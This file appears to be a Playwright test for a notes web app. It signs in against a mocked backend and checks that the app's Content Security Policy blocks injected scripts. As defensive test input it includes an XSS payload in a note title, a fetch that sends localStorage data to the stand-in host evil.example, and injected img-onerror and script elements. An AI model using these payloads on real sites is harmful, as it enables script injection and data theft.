"""Signs in to web/ against a fake database and checks the browser lock-down. Run: python3 tests/web.py"""
import functools, http.server, json, threading, time
from pathlib import Path
from playwright.sync_api import sync_playwright

WEB = Path(__file__).resolve().parent.parent / "web"
USER = {"id": "u1", "aud": "authenticated", "email": "me@example.com"}
CORS = {"access-control-allow-origin": "*", "access-control-allow-headers": "*", "access-control-allow-methods": "*"}


class Quiet(http.server.SimpleHTTPRequestHandler):
    def log_message(self, *a): pass


srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), functools.partial(Quiet, directory=str(WEB)))
threading.Thread(target=srv.serve_forever, daemon=True).start()
now = int(time.time() * 1000)
rows = {1: {"id": 1, "kind": "LIST", "title": "Shop <img src=x onerror=alert(1)>", "body": "", "color": 0, "labels": ["Home"], "pinned": True, "deleted": False,
            "updated": now, "items": [{"id": 11, "text": "Milk", "done": False, "urgent": True}]},
        2: {"id": 2, "kind": "TEXT", "title": "Idea", "body": "First line", "items": [], "color": 0, "labels": [], "pinned": False, "deleted": False, "updated": now}}
outside, saved = [], []


def api(route):
    r = route.request
    if r.method == "OPTIONS": return route.fulfill(status=204, headers=CORS)
    if "/auth/v1/token" in r.url:
        return route.fulfill(json={"access_token": "a.b.c", "refresh_token": "r", "token_type": "bearer", "expires_in": 3600, "expires_at": int(time.time()) + 3600, "user": USER}, headers=CORS)
    if "/auth/v1/logout" in r.url: return route.fulfill(status=204, headers=CORS)
    if "/rest/v1/notes_app" in r.url:
        if r.method == "GET": return route.fulfill(json=list(rows.values()), headers=CORS)
        body = json.loads(r.post_data); saved.append(body); rows[body["id"]] = body
        return route.fulfill(json={"updated": int(time.time() * 1000)}, headers=CORS)
    outside.append(r.url); route.abort()


with sync_playwright() as p:
    b = p.chromium.launch()
    pg = b.new_page(viewport={"width": 1280, "height": 800})
    errors, blocked = [], []
    pg.on("pageerror", lambda e: errors.append(str(e)))
    pg.on("console", lambda m: blocked.append(m.text) if "Content Security Policy" in m.text else None)
    sockets = []
    pg.route_web_socket("**/realtime/**", lambda ws: sockets.append(ws.url))
    pg.route("**/*", lambda r: r.continue_() if "127.0.0.1" in r.request.url else api(r))
    url = f"http://127.0.0.1:{srv.server_port}/"
    pg.goto(url)
    pg.fill("#email", "me@example.com"); pg.fill("#pw", "secret123"); pg.click("button[type=submit]")
    pg.wait_for_selector(".row"); assert pg.locator(".row").count() == 2
    pg.reload(); pg.wait_for_selector(".row")  # still signed in
    pg.click(".row:has-text('Idea') .head"); pg.fill("#bodytext", "First line\nSecond line"); pg.wait_for_timeout(1000)
    assert saved[-1]["body"] == "First line\nSecond line" and rows[1]["title"].startswith("Shop")
    assert sockets and sockets[0].startswith("wss://ruiswtdduencfkbhobmh.supabase.co/"), sockets
    assert not errors and not blocked and not outside, (errors, blocked, outside)
    # Now try what an injected script would try
    blocked.clear()
    assert pg.evaluate("fetch('https://evil.example/?' + localStorage.length).then(() => 'sent', () => 'stopped')") == "stopped"
    pg.evaluate("document.body.insertAdjacentHTML('beforeend', '<img src=x onerror=\"window.hacked=1\">')")
    pg.evaluate("{ const s = document.createElement('script'); s.textContent = 'window.hacked=1'; document.body.append(s); }")
    pg.wait_for_timeout(300)
    assert pg.evaluate("window.hacked") is None and len(blocked) >= 3, blocked
    pg.screenshot(path="/tmp/web.png")
    b.close()
print("web OK")
